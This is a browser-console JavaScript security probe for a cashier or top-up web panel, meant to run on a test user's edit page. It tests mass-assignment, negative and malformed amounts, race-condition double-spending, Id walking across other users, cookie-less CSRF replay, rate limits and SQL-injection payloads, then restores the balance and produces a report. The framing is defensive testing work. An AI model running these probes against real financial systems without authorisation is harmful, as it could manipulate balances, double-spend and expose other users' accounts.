/* =====================================================================
   CASHIER PANEL PROBE — DevTools console edition
   ---------------------------------------------------------------------
   1. Log in to the panel as the demo cashier (Mourouj5p).
   2. Open the "Cash register - User edit" page of a TEST user
      (the page with Id / Nickname / Balance and the
       TopUp / Withdrawal form).
   3. F12 → Console → paste this WHOLE file → Enter.
   4. Watch the blue overlay (top-right). It ends with a summary,
      a "Download report.md" button and a "Copy report text" button.
   5. Send the report (or the FAIL lines) back for diagnosis.

   Zero dependencies. Non-interactive. Same-origin only.
   It restores the test user's balance at the end (T0R).
   Works with query-style (?Id=123) or path-style (/user-edit/123) user URLs.

   If auto-discovery fails, the T0X line prints page DIAGNOSTICS; either
   fill CFG.manual (see below) or send the diagnostics to the analyst.
   ===================================================================== */
(async () => {
'use strict';

/* ---------------- CONFIG (edit only if names differ) ---------------- */
const CFG = {
  topup: 'TopUp',          // name of the TopUp input
  withdraw: 'Withdrawal',  // name of the Withdrawal input
  raceWorkers: 10,         // concurrent withdrawals for the race test
  raceAmount: 10,          // TND per concurrent withdrawal
  rateRounds: 8,           // rapid top-ups for the rate-limit test
  aggressive: false,       // true: also try 999999999999 / 1e10
                           // (NOT recommended on a shared demo account)
  walkSteps: [1, 10, 100], // Id-walk distances (GET only)
  /* MANUAL MODE — use when auto-discovery says "No TopUp/Withdrawal form".
     Do a real 1-TND TopUp with the DevTools Network tab open, look at the
     POST request, then fill in action/method/fields and set enabled=true. */
  manual: {
    enabled: false,
    action: '',            // e.g. '/user-edit/394822' or full URL
    method: 'POST',
    fields: {},            // fixed fields always sent, e.g. { Id: '394822' }
  },
};

/* ---------------- helpers ---------------- */
const sleep = ms => new Promise(r => setTimeout(r, ms));
const esc = s => String(s).replace(/[&<>"]/g,
  c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
const round2 = x => Math.round(x * 100) / 100;
const replaceLast = (str, find, rep) => {
  const i = str.lastIndexOf(find);
  return i === -1 ? str : str.slice(0, i) + rep + str.slice(i + find.length);
};

const SQL_RE = /(SQLSTATE|mysql_|PDO::|Unclosed|syntax error|System\.Data\.OleDb|ODBC|ORA-\d+|You have an error in your SQL|Warning:\s)/i;
const BAL_RE = /balance[\s\S]{0,400}?(-?\d[\d,]*(?:[.,]\d+)?)/i;
const NICK_RE = /nickname[\s\S]{0,300}?([a-z0-9_\-]{3,})/i;
const ID_RE = /\bid\b[\s\S]{0,200}?(\d+)/i;

/* ---------------- overlay UI ---------------- */
const box = document.createElement('div');
box.id = 'cashier-probe-box';
box.style.cssText = 'position:fixed;top:0;right:0;width:600px;max-height:92vh;overflow:auto;background:#0b0f14;color:#cfe3ff;z-index:2147483647;font:12px/1.55 ui-monospace,Consolas,monospace;padding:14px;border:1px solid #3b82f6;box-shadow:0 0 24px rgba(0,0,0,.5)';
document.body.appendChild(box);
const logEl = document.createElement('div');
logEl.id = 'cp-log';
box.innerHTML = '<div style="color:#60a5fa;font-weight:700">CASHIER PANEL PROBE — running…</div>';
box.appendChild(logEl);

const results = [];
const row = (id, name, status, detail) => {
  const colors = { FAIL: '#f87171', WARN: '#fbbf24', INFO: '#94a3b8', PASS: '#4ade80', SKIP: '#64748b' };
  const d = document.createElement('div');
  d.innerHTML = '<b style="color:' + (colors[status] || '#fff') + '">[' + status + ']</b> <b>' +
    esc(id) + ' ' + esc(name) + '</b><div style="white-space:pre-wrap;color:#cbd5e1">' +
    esc(detail) + '</div>';
  logEl.appendChild(d);
  console.log('[probe][' + status + '] ' + id + ' ' + name);
  results.push({ id, name, status, detail });
};

/* ---------------- page / form plumbing ---------------- */
async function fetchPage(url) {
  const r = await fetch(url || location.href, { credentials: 'same-origin' });
  let t = '';
  try { t = (await r.text()).slice(0, 300000); } catch (e) {}
  return { status: r.status, text: t, ok: r.ok };
}
const parseBal = t => { const m = t.match(BAL_RE); return m ? parseFloat(m[1].replace(/,/g, '')) : null; };
async function readState() {
  const { status, text } = await fetchPage();
  return {
    status,
    balance: parseBal(text),
    nick: (text.match(NICK_RE) || [])[1] || null,
    id: (text.match(ID_RE) || [])[1] || null,
    text,
  };
}

/* ---------------- discovery ---------------- */
/* collect forms/inputs from the page AND any same-origin iframes */
const docs = [document];
for (const fr of document.querySelectorAll('iframe')) {
  try { if (fr.contentDocument && fr.contentDocument.body) docs.push(fr.contentDocument); } catch (e) {}
}
const forms = docs.flatMap(d => Array.from(d.querySelectorAll('form')));
const allInputs = docs.flatMap(d => Array.from(d.querySelectorAll('input,select,textarea')));
const allButtons = docs.flatMap(d => Array.from(d.querySelectorAll('button, input[type=submit]')));

const findAmountForm = list => list.find(f => {
  const ns = Array.from(f.querySelectorAll('[name]')).map(i => i.name.toLowerCase());
  return ns.some(n => /top.?up|deposit|credit/i.test(n)) &&
         ns.some(n => /withdraw|cash.?out/i.test(n));
}) || list.find(f =>
  Array.from(f.querySelectorAll('input[type=text],input:not([type])')).filter(i => i.name).length >= 2
) || null;

let form = null;
let baseFields = null;
let formAction = location.href;
let formMethod = 'POST';
const MANUAL = !!(CFG.manual && CFG.manual.enabled);

if (MANUAL) {
  formAction = new URL((CFG.manual.action || '').trim() || location.pathname, location.href).href;
  formMethod = ((CFG.manual.method || 'post') + '').toUpperCase();
  baseFields = Object.assign({}, CFG.manual.fields || {});
} else {
  form = findAmountForm(forms);
  if (form) {
    baseFields = {};
    for (const i of form.querySelectorAll('[name]')) {
      if (i.type === 'checkbox' && !i.checked) continue;
      baseFields[i.name] = i.value || '';
    }
    formAction = new URL(form.getAttribute('action') || location.pathname, location.href).href;
    formMethod = (form.getAttribute('method') || 'get').toUpperCase();
  }
}

if (!form && !MANUAL) {
  const diag =
    'URL: ' + location.href + '\n' +
    'title: ' + (document.title || '(none)') + '\n' +
    'forms: ' + (forms.length || '0') +
    (forms.length
      ? '\n' + forms.map(f => '  action=' + (f.getAttribute('action') || '(empty)') +
        '  method=' + (f.getAttribute('method') || 'get') + '\n  inputs: ' +
        (Array.from(f.querySelectorAll('input,select,textarea,button')).map(i =>
          i.tagName.toLowerCase() + (i.type ? ':' + i.type : '') +
          (i.name ? ' name="' + i.name + '"' : ' NO-NAME') +
          (i.value ? ' val="' + String(i.value).slice(0, 20) + '"' : '')).join(' | ') || '(no inputs)')
      ).join('\n')
      : '\n  (none found — form may be JS-rendered or inside a cross-origin iframe)') + '\n' +
    'all inputs on page: ' + (allInputs.map(i =>
      i.tagName.toLowerCase() + (i.type ? ':' + i.type : '') +
      (i.name ? ' name="' + i.name + '"' : ' NO-NAME') +
      (i.placeholder ? ' ph="' + i.placeholder + '"' : '')).join(' | ') || 'none') + '\n' +
    'buttons: ' + (allButtons.map(b =>
      '"' + (((b.value || (b.textContent || '').trim()) || '(no text)').slice(0, 30)) +
      (b.name ? ' name="' + b.name + '"' : '') + '"').join(' | ') || 'none');
  row('T0X', 'Target form', 'FAIL',
    'No TopUp/Withdrawal form auto-detected on this page.\n\nDIAGNOSTICS:\n' + diag +
    '\n\nNEXT STEPS (any one):\n' +
    '(a) FASTEST — while on this page: DevTools → Network tab, do a real 1-TND TopUp, ' +
    'right-click the POST request → Copy → "Copy as cURL (bash)" and paste it here in the chat. ' +
    'I will tune the script to the exact field names in one shot.\n' +
    '(b) Set CFG.manual: enabled=true, action="<the form action URL>", method="POST", ' +
    'fields={ ...any fixed fields... }, and set CFG.topup / CFG.withdraw to the real input names, then re-run.\n' +
    '(c) Make sure this is the page that SHOWS the TopUp / Withdrawal inputs (your screenshot page); ' +
    'if they appear after a click, open that page and re-run.');
  return finish();
}

/* POST the form (optionally WITHOUT cookies = CSRF/no-session replay) */
async function act(fields, opts) {
  opts = opts || {};
  const body = new URLSearchParams();
  for (const k in baseFields) body.set(k, baseFields[k]);
  for (const k in fields) body.set(k, fields[k]);
  const r = await fetch(formAction, {
    method: formMethod,
    credentials: opts.omit ? 'omit' : 'same-origin',
    body,
    redirect: 'follow',
  });
  let txt = '';
  try { txt = (await r.text()).slice(0, 4000); } catch (e) {}
  return { status: r.status, text: txt };
}

/* ---------------- battery ---------------- */
const start = await readState();
row('T00', 'Session + target', 'PASS',
  'page: ' + location.href + '\nform: ' + formMethod + ' ' + formAction +
  '\nfields: ' + Object.keys(baseFields).join(', ') +
  '\nuser Id=' + start.id + ' nick=' + start.nick + ' balance=' + start.balance);

/* T01 — unauthenticated access (same URL, cookies stripped) */
{
  const r = await fetch(location.href, { credentials: 'omit' });
  const t = (await r.text()).slice(0, 10000);
  const bal = parseBal(t);
  if (r.status === 200 && bal !== null)
    row('T01', 'Unauthenticated access', 'FAIL',
      'GET of this page with NO cookies returned 200 and a real balance (' + bal +
      '). Anyone who knows the URL can open it. Fix: enforce session auth on EVERY panel page.');
  else if (r.status === 200)
    row('T01', 'Unauthenticated access', /login|password/i.test(t.slice(0, 2000)) ? 'PASS' : 'INFO',
      'no cookies → 200 ' + (/login|password/i.test(t.slice(0, 2000)) ? 'login page (not exposed)' : '— inspect manually'));
  else
    row('T01', 'Unauthenticated access', 'PASS', 'no cookies → HTTP ' + r.status + ' (denied/redirect)');
}

/* T02 — session cookie flags (what JS can see) */
{
  const names = document.cookie ? document.cookie.split(';').map(c => c.trim().split('=')[0]) : [];
  const sess = names.filter(n => !/csrf|token|xsrf/i.test(n));
  let status = 'PASS';
  let detail = 'cookies visible to JS: ' + (names.join(', ') || '(none)');
  if (sess.length) {
    status = 'FAIL';
    detail += '\nSESSION cookie(s) ' + sess.join(', ') + ' readable via document.cookie → NOT HttpOnly (any XSS can steal the session).';
  }
  detail += '\nSecure + SameSite cannot be read by JS — check DevTools → Application → Cookies → ' + (sess[0] || '(session cookie)') + '.';
  row('T02', 'Session cookie flags', status, detail);
}

/* T04 — mass-assignment / extra-field injection */
{
  const before = (await readState()).balance;
  const extra = { balance: '777', user_balance: '777', amount: '777', cash: '777', credit: '777',
                  role: 'admin', is_banned: '0', banned: '0', op: 'topup', type: 'topup' };
  const f = {}; f[CFG.topup] = '1'; f[CFG.withdraw] = '';
  Object.assign(f, extra);
  await act(f);
  const after = (await readState()).balance;
  const delta = (before != null && after != null) ? round2(after - before) : null;
  if (delta != null && delta === 0)
    row('T04', 'Mass-assignment', 'WARN',
      'op with extra fields applied nothing (delta 0) — operation detection may depend on the exact fields sent.');
  else if (delta != null && Math.abs(delta - 1) > 0.01)
    row('T04', 'Mass-assignment', 'FAIL',
      'extra fields sent (balance/amount/role=…) → balance delta ' + delta + ' (expected 1). Handler reads unexpected parameters.');
  else if ((await fetchPage()).text.includes('777'))
    row('T04', 'Mass-assignment', 'INFO', 'sentinel value 777 is echoed in the page; delta ' + delta + '. Review.');
  else
    row('T04', 'Mass-assignment', 'PASS', 'extra fields ignored; delta ' + delta + '.');
}

/* T05 — both TopUp and Withdrawal set at once */
{
  const before = (await readState()).balance;
  const f = {}; f[CFG.topup] = '10'; f[CFG.withdraw] = '10';
  await act(f);
  const after = (await readState()).balance;
  const delta = (before != null && after != null) ? round2(after - before) : null;
  if (delta == null) row('T05', 'Both fields set', 'INFO', 'could not parse balance; HTTP flow worked.');
  else if (Math.abs(delta) < 0.01)
    row('T05', 'Both fields set', 'PASS', 'TopUp=10 & Withdrawal=10 → net ' + delta + ' (one op applied or they cancel).');
  else if (delta === 10)
    row('T05', 'Both fields set', 'INFO', 'both set → only TopUp applied. OK if documented; better to reject ambiguous requests.');
  else
    row('T05', 'Both fields set', 'WARN', 'both set → net delta ' + delta + '. Ambiguous semantics — an attacker can combine fields to bend the net effect.');
}

/* T06 — amount manipulation (capped) */
{
  const PAY = [['zero', '0'], ['negative', '-1'], ['negative_10', '-10'], ['big', '99999'],
               ['sci', '1e3'], ['float', '1.5'], ['hex', '0x10'], ['plus', '+5'],
               ['alpha', 'abc'], ['comma', '1,5'], ['inject', "' OR '1'='1"]];
  if (CFG.aggressive) PAY.push(['huge', '999999999999'], ['sci_big', '1e10']);
  let bal = (await readState()).balance;
  const lines = []; const problems = [];
  for (const field of [CFG.topup, CFG.withdraw]) {
    for (const [name, val] of PAY) {
      const f = {}; f[CFG.topup] = ''; f[CFG.withdraw] = ''; f[field] = val;
      const r = await act(f);
      const b2 = (await readState()).balance;
      const delta = (bal != null && b2 != null) ? round2(b2 - bal) : null;
      const crash = r.status >= 500 || SQL_RE.test(r.text);
      const legit = (field === CFG.topup && delta != null && delta > 0 && delta < 100) ||
                    (field === CFG.withdraw && delta != null && delta > -100 && delta < 0);
      let verdict = (legit || ((delta === 0 || delta == null) && !crash)) ? 'PASS' : 'FAIL';
      if (crash) verdict = 'WARN';
      lines.push(field + ' = ' + JSON.stringify(val) + '  →  HTTP ' + r.status +
                 ', delta ' + delta + '  [' + verdict + (crash ? ', crash/DB-error' : '') + ']');
      if (verdict === 'FAIL') problems.push(field + '="' + val + '" → delta ' + delta);
      if (b2 != null) bal = b2;
      await sleep(120);
    }
  }
  row('T06', 'Amount manipulation (capped)', problems.length ? 'FAIL' : 'PASS',
    lines.join('\n') + (problems.length ? '\n\nMANIPULABLE: ' + problems.join('; ') : ''));
}

/* T07 — concurrent double-spend (race) */
{
  const before = (await readState()).balance;
  const f = {}; f[CFG.topup] = ''; f[CFG.withdraw] = String(CFG.raceAmount);
  const rs = await Promise.all(Array.from({ length: CFG.raceWorkers }, () => act(f)));
  const after = (await readState()).balance;
  const floor = (before != null) ? round2(before - CFG.raceAmount) : null;
  const oks = rs.filter(r => r.status >= 200 && r.status < 500).length;
  if (before != null && after != null && after < floor - 0.01)
    row('T07', 'Race double-spend', 'FAIL',
      CFG.raceWorkers + ' concurrent withdrawals of ' + CFG.raceAmount + ' TND (balance ' + before +
      ') → ' + oks + ' HTTP-ok, final ' + after + ' (floor ' + floor + '). ' +
      round2(before - after - CFG.raceAmount) + ' TND DOUBLE-SPENT. No atomic read-modify-write on the balance.');
  else
    row('T07', 'Race double-spend', 'PASS',
      CFG.raceWorkers + ' concurrent withdrawals of ' + CFG.raceAmount + ' TND → final ' + after + ' (floor ' + floor + '). Atomicity holds.');
}

/* T08 — Id walk (horizontal access; GET only) */
{
  const idmQ = location.search.match(/[?&]([Ii][Dd])=(\d+)/);
  const idmP = location.pathname.match(/\/(\d+)(?:[/?#]|$)/);
  const ownId = idmQ ? Number(idmQ[2]) : (idmP ? Number(idmP[1]) : null);
  if (ownId == null) {
    row('T08', 'Id walk', 'SKIP', 'current URL has no user id (?Id=<n> or path like /user-edit/123) — open the user-edit page to enable this test.');
  } else {
    const own = (await readState()).nick;
    const lines = []; const others = [];
    const candUrl = cand => {
      if (idmQ) { const u = new URL(location.href); u.searchParams.set(idmQ[1], String(cand)); return u.href; }
      return replaceLast(location.href.split('#')[0], idmP[1], String(cand));
    };
    for (const step of CFG.walkSteps) for (const d of [-1, 1]) {
      const cand = ownId + d * step;
      if (cand < 1) continue;
      const st = await fetchPage(candUrl(cand));
      const bal = parseBal(st.text);
      const nick = (st.text.match(NICK_RE) || [])[1] || null;
      const visible = bal != null || (nick && nick !== own);
      if (visible && nick && nick !== own) others.push('id=' + cand + ' (' + nick + ', ' + bal + ')');
      lines.push('id=' + cand + ' → HTTP ' + st.status + ', nick=' + (nick || '-') + ', bal=' + bal + (visible ? '  VISIBLE' : ''));
      await sleep(120);
      if (others.length >= 4) break;
    }
    if (others.length)
      row('T08', 'Id walk', 'INFO', lines.join('\n') + '\n\nThe cashier can open OTHER users: ' + others.join(', ') +
        '. Confirm this is intended (any cashier may edit any user); if access must follow the partner tree, enforce it server-side.');
    else
      row('T08', 'Id walk', 'PASS', lines.join('\n'));
  }
}

/* T10 — CSRF: replay the cash action WITHOUT cookies */
{
  const before = (await readState()).balance;
  const f = {}; f[CFG.topup] = '1'; f[CFG.withdraw] = '';
  const r = await act(f, { omit: true });
  const after = (await readState()).balance;
  const delta = (before != null && after != null) ? round2(after - before) : null;
  if (delta != null && Math.abs(delta) > 0.005)
    row('T10', 'CSRF (no-session replay)', 'FAIL',
      'POST ' + CFG.topup + '=1 with NO cookies → HTTP ' + r.status + ', balance moved ' + delta +
      '. The action is not bound to the session and/or has no CSRF token — a malicious page can fire cash operations against a logged-in cashier.');
  else
    row('T10', 'CSRF (no-session replay)', 'PASS', 'no-cookie POST → HTTP ' + r.status + ', no balance change.');
}

/* T12 — rate limiting on cash actions */
{
  const codes = [];
  const f = {}; f[CFG.topup] = '1'; f[CFG.withdraw] = '';
  for (let i = 0; i < CFG.rateRounds; i++) {
    const r = await act(f);
    codes.push(r.status);
    await sleep(150);
  }
  const distinct = Array.from(new Set(codes));
  if (distinct.length > 1 || distinct[0] !== 200)
    row('T12', 'Rate limiting', 'PASS', CFG.rateRounds + ' rapid top-ups → statuses ' + distinct.join('/') + ' — throttling present.');
  else
    row('T12', 'Rate limiting', 'INFO', CFG.rateRounds + ' rapid top-ups all HTTP 200, no lockout/CAPTCHA. Add per-cashier rate limits + anomaly alerts on cash actions.');
}

/* T13 — SQLi / crash smoke on Id and amount */
{
  const probes = ["'", '"', '--', '1 OR 1=1', '1; SELECT 1--'];
  const hits = [];
  const idmQ = location.search.match(/[?&]([Ii][Dd])=(\d+)/);
  const idmP = location.pathname.match(/\/(\d+)(?:[/?#]|$)/);
  for (const val of probes) {
    if (idmQ) {
      const u = new URL(location.href);
      u.searchParams.set(idmQ[1], val);
      const st = await fetchPage(u.href);
      if (SQL_RE.test(st.text) || (st.status >= 500 && /error|exception|syntax/i.test(st.text)))
        hits.push('GET Id="' + val + '" → ' + st.status + ' + DB-error signature');
    } else if (idmP) {
      const st = await fetchPage(replaceLast(location.href.split('#')[0], idmP[1], encodeURIComponent(val)));
      if (SQL_RE.test(st.text) || (st.status >= 500 && /error|exception|syntax/i.test(st.text)))
        hits.push('GET id="' + val + '" (in path) → ' + st.status + ' + DB-error signature');
    }
    const f = {}; f[CFG.topup] = val; f[CFG.withdraw] = '';
    const r = await act(f);
    if (SQL_RE.test(r.text) || (r.status >= 500 && /error|exception|syntax/i.test(r.text)))
      hits.push('POST ' + CFG.topup + '="' + val + '" → ' + r.status + ' + DB-error signature');
    await sleep(120);
  }
  if (hits.length)
    row('T13', 'SQLi/crash smoke', 'FAIL', hits.join('\n') + '\nUse prepared/parameterized statements everywhere; suppress DB errors from responses.');
  else
    row('T13', 'SQLi/crash smoke', 'PASS', 'no DB-error signatures on ' + (probes.length * 2) + ' probes (smoke test only, not a full injection audit).');
}

/* T0R — restore the test user's balance */
{
  const fin = (await readState()).balance;
  const startBal = start.balance;
  const drift = (startBal != null && fin != null) ? round2(fin - startBal) : null;
  if (drift == null) {
    row('T0R', 'Balance restore', 'SKIP', 'could not parse balance before/after');
  } else if (Math.abs(drift) <= 0.005) {
    row('T0R', 'Balance restore', 'PASS', 'no drift; balance unchanged at ' + fin + '.');
  } else {
    const f = {};
    if (drift > 0) { f[CFG.topup] = ''; f[CFG.withdraw] = drift.toFixed(2); }
    else { f[CFG.withdraw] = ''; f[CFG.topup] = (-drift).toFixed(2); }
    await act(f);
    const now = (await readState()).balance;
    const ok = now != null && Math.abs(now - startBal) < 0.02;
    row('T0R', 'Balance restore', ok ? 'PASS' : 'FAIL',
      'probe drift: ' + drift + ' TND → compensating ' + (drift > 0 ? 'withdrawal' : 'topup') + ' ' +
      Math.abs(drift).toFixed(2) + ' → balance now ' + now + ' (start was ' + startBal + ').');
  }
}

row('NOTE', 'Not covered from the console', 'INFO',
  'T03 session fixation (needs a pre-login cookie), T11 logout invalidation (would kill YOUR session), T14 reset-password abuse (needs that form). Use the capture kit (test_cashier.py) if you need those.');

return finish();

/* ---------------- report ---------------- */
function finish() {
  const c = {};
  for (const r of results) c[r.status] = (c[r.status] || 0) + 1;
  const sum = Object.keys(c).map(k => k + '=' + c[k]).join('  ');

  box.querySelector('div').textContent = 'CASHIER PANEL PROBE — done';
  const sdiv = document.createElement('div');
  sdiv.innerHTML = '<hr><b style="color:#fff">SUMMARY: ' + esc(sum) + '</b>';
  const md = ['# Cashier Console Probe Report', '',
    '- **Target:** ' + location.origin + location.pathname,
    '- **Date:** ' + new Date().toISOString(),
    '- **User-edit URL:** ' + location.href, '',
    '- **Summary:** ' + sum, ''];
  for (const r of results) md.push('## ' + r.id + ' — ' + r.name + ' — **' + r.status + '**', '', r.detail, '');
  const mdText = md.join('\n');

  const a = document.createElement('a');
  const blob = new Blob([mdText], { type: 'text/markdown' });
  a.href = URL.createObjectURL(blob);
  a.download = 'cashier-probe-report.md';
  a.textContent = '⬇ Download report.md';
  a.style.cssText = 'display:inline-block;background:#1d4ed8;color:#fff;padding:6px 10px;margin:8px 6px 0 0;border-radius:4px;cursor:pointer';
  a.onclick = () => a.click();

  const cp = document.createElement('a');
  cp.textContent = '📋 Copy report text';
  cp.style.cssText = 'display:inline-block;background:#334155;color:#fff;padding:6px 10px;margin:8px 6px 0 0;border-radius:4px;cursor:pointer';
  cp.onclick = () => {
    (navigator.clipboard ? navigator.clipboard.writeText(mdText) : Promise.reject())
      .then(() => cp.textContent = 'copied ✓')
      .catch(() => alert('Copy failed — use Download instead.\n\n' + sum));
  };

  const cl = document.createElement('a');
  cl.textContent = '✕ close';
  cl.style.cssText = 'display:inline-block;background:#450a0a;color:#fecaca;padding:6px 10px;margin:8px 0 0 0;border-radius:4px;cursor:pointer';
  cl.onclick = () => box.remove();

  sdiv.appendChild(document.createElement('br'));
  sdiv.appendChild(a); sdiv.appendChild(cp); sdiv.appendChild(cl);
  logEl.appendChild(sdiv);
  console.log('[probe] SUMMARY ' + sum);
  window.__probeResult = { summary: c, results };
  return { summary: c, results };
}
})().catch(e => { console.error('[probe] fatal', e); return { error: String(e && e.stack || e) }; });
